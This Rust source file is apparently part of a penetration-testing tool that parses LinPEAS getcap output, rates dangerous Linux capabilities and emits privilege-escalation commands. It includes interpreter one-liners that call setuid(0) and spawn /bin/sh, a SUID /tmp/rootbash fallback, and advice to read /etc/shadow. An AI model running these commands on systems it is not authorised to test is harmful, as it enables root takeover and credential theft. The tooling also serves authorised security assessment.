//! Analyze Linux capabilities findings from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::{lookup_capabilities, Finding};
use crate::util::{basename, normalize_binary_name, replace_binary};

fn getcap_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^(\S+)\s+=\s+(\S+)$").unwrap())
}

/// Dangerous capabilities that can lead to privilege escalation.
const EXPLOITABLE_CAPS: [&str; 7] = [
    "cap_setuid",
    "cap_setgid",
    "cap_dac_override",
    "cap_dac_read_search",
    "cap_sys_admin",
    "cap_sys_ptrace",
    "cap_net_raw",
];

/// Caps that are always CRITICAL regardless of GTFOBins coverage.
const ALWAYS_CRITICAL_CAPS: [&str; 3] = ["cap_setuid", "cap_setgid", "cap_sys_admin"];

/// Caps that bypass file permission checks.
const DAC_CAPS: [&str; 2] = ["cap_dac_override", "cap_dac_read_search"];

/// Interpreter binaries that can trivially exploit cap_setuid.
/// Template uses `{path}` for the full path.
const CAP_SETUID_INTERPRETERS: [(&str, &str); 11] = [
    ("python", "{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"),
    ("python2", "{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"),
    ("python3", "{path} -c 'import os; os.setuid(0); os.system(\"/bin/sh\")'"),
    ("perl", "{path} -e 'use POSIX qw(setuid); POSIX::setuid(0); exec \"/bin/sh\";'"),
    ("node", "{path} -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0,1,2]})'"),
    ("nodejs", "{path} -e 'process.setuid(0); require(\"child_process\").spawn(\"/bin/sh\", {stdio: [0,1,2]})'"),
    ("ruby", "{path} -e 'Process::Sys.setuid(0); exec \"/bin/sh\"'"),
    ("php", "{path} -r 'posix_setuid(0); system(\"/bin/sh\");'"),
    ("lua", "{path} -e 'require(\"os\"); os.execute(\"/bin/sh\")'"),
    ("wish", "echo 'exec /bin/sh' | {path}"),
    ("tclsh", "echo 'exec /bin/sh' | {path}"),
];

/// Effect model: what each dangerous capability actually grants the attacker.
pub fn capability_effects(caps: &str) -> Vec<&'static str> {
    let mut out: Vec<&'static str> = Vec::new();
    for name in cap_names(caps) {
        let effect = match name.as_str() {
            "cap_setuid" => "set UID of the process (root shell if the binary can execute code)",
            "cap_setgid" => "set GID of the process (group-level access, e.g. root-group files)",
            "cap_dac_override" => "bypass file read/write/execute permission checks (read /etc/shadow, write /etc/passwd)",
            "cap_dac_read_search" => "bypass file read permission checks and directory traversal (read /etc/shadow)",
            "cap_sys_admin" => "mount filesystems / create namespaces (bind-mount over /, container escape)",
            "cap_sys_ptrace" => "ptrace any process — inject code into a root process",
            "cap_net_raw" => "open raw sockets (packet sniffing; low direct privesc value)",
            _ => continue,
        };
        if !out.contains(&effect) {
            out.push(effect);
        }
    }
    out
}

/// Extract binary paths and capability strings from getcap output.
pub fn parse_capabilities_section(section_text: &str) -> Vec<(String, String)> {
    let mut results: Vec<(String, String)> = Vec::new();
    let mut seen: Vec<String> = Vec::new();

    for line in section_text.lines() {
        let stripped = line.trim();
        if stripped.is_empty() {
            continue;
        }
        let Some(caps) = getcap_re().captures(stripped) else {
            continue;
        };
        let path = caps[1].to_string();
        let capstr = caps[2].to_string();
        if !seen.contains(&path) {
            seen.push(path.clone());
            results.push((path, capstr));
        }
    }
    results
}

fn cap_names(caps: &str) -> impl Iterator<Item = String> + '_ {
    caps.split(',').map(|part| {
        part.split('+')
            .next()
            .unwrap_or("")
            .split('=')
            .next()
            .unwrap_or("")
            .trim()
            .to_lowercase()
    })
}

/// Return True if the capabilities string contains a dangerous capability.
pub fn is_exploitable_cap(caps: &str) -> bool {
    cap_names(caps).any(|n| EXPLOITABLE_CAPS.contains(&n.as_str()))
}

fn has_cap_setuid(caps: &str) -> bool {
    cap_names(caps).any(|n| n == "cap_setuid")
}

fn has_any_cap(caps: &str, wanted: &[&str]) -> bool {
    cap_names(caps).any(|n| wanted.contains(&n.as_str()))
}

fn interpreter_cap_command(full_path: &str) -> Option<String> {
    for candidate in normalize_binary_name(basename(full_path)) {
        if let Some((_, template)) = CAP_SETUID_INTERPRETERS
            .iter()
            .find(|(name, _)| *name == candidate)
        {
            return Some(template.replace("{path}", full_path));
        }
    }
    None
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    let mut findings: Vec<Finding> = Vec::new();

    for (full_path, caps) in parse_capabilities_section(section_text) {
        let exploitable = is_exploitable_cap(&caps);

        let mut matched_as: Option<String> = None;
        let mut commands: Vec<String> = Vec::new();

        if exploitable {
            // Interpreter + cap_setuid → specific one-liner (highest priority)
            if has_cap_setuid(&caps) {
                if let Some(interp_cmd) = interpreter_cap_command(&full_path) {
                    commands = vec![interp_cmd];
                }
            }
            // Fall back to GTFOBins capabilities commands
            if commands.is_empty() {
                for candidate in normalize_binary_name(basename(&full_path)) {
                    let cmds = lookup_capabilities(&candidate);
                    if !cmds.is_empty() {
                        matched_as = Some(candidate.clone());
                        commands = replace_binary(&cmds, &candidate, &full_path);
                        break;
                    }
                }
            }
        }

        let is_always_critical = has_any_cap(&caps, &ALWAYS_CRITICAL_CAPS);

        if is_always_critical && commands.is_empty() {
            commands = vec![
                format!("# {full_path} has {caps} - manual exploit:"),
                format!(
                    "cp /bin/bash /tmp/rootbash && {full_path} -c 'chmod +s /tmp/rootbash' && /tmp/rootbash -p"
                ),
            ];
        }

        let severity: &str = if exploitable && (!commands.is_empty() || is_always_critical) {
            "CRITICAL"
        } else if exploitable {
            "HIGH"
        } else {
            "INFO"
        };

        let effects = capability_effects(&caps);
        let mut finding = Finding {
            binary: Some(basename(&full_path).to_string()),
            full_path: Some(full_path.clone()),
            caps: Some(caps.clone()),
            severity: severity.to_string(),
            ftype: "capabilities".to_string(),
            commands,
            effect: if effects.is_empty() {
                None
            } else {
                Some(effects.join("; "))
            },
            ..Default::default()
        };
        if let Some(m) = matched_as {
            finding.matched_as = Some(m);
        }

        // For dac caps without a direct exploit, add an investigation note
        if severity == "HIGH" && finding.commands.is_empty() && has_any_cap(&caps, &DAC_CAPS) {
            finding.note = Some(format!(
                "{caps} — {}: try reading /etc/shadow (cat /etc/shadow) or overwriting protected files with this binary's file access; no direct shell command exists.",
                finding.effect.as_deref().unwrap_or("bypasses file permission checks")
            ));
        }

        findings.push(finding);
    }

    findings
}

#[cfg(test)]
mod effect_tests {
    use super::*;

    #[test]
    fn effect_model_describes_dangerous_caps() {
        let e = capability_effects("cap_dac_override,cap_setuid+ep");
        assert!(e.iter().any(|x| x.contains("bypass file read/write")));
        assert!(e.iter().any(|x| x.contains("set UID")));
        assert!(capability_effects("cap_net_bind_service+ep").is_empty());

        let fs = analyze("/usr/bin/python3 = cap_setuid+ep\n/sbin/foo = cap_dac_override+ep\n");
        assert_eq!(fs.len(), 2);
        assert!(fs[0].effect.as_deref().unwrap().contains("set UID"));
        assert!(fs[0].commands.iter().any(|c| c.contains("os.setuid(0)")));
        // DAC cap without a GTFOBins interpreter → HIGH + effect + note
        let dac = fs.iter().find(|f| f.caps.as_deref() == Some("cap_dac_override+ep")).unwrap();
        assert_eq!(dac.severity, "HIGH");
        assert!(dac.effect.as_deref().unwrap().contains("/etc/shadow"));
        assert!(dac.note.as_deref().unwrap().contains("no direct shell command"));
    }
}
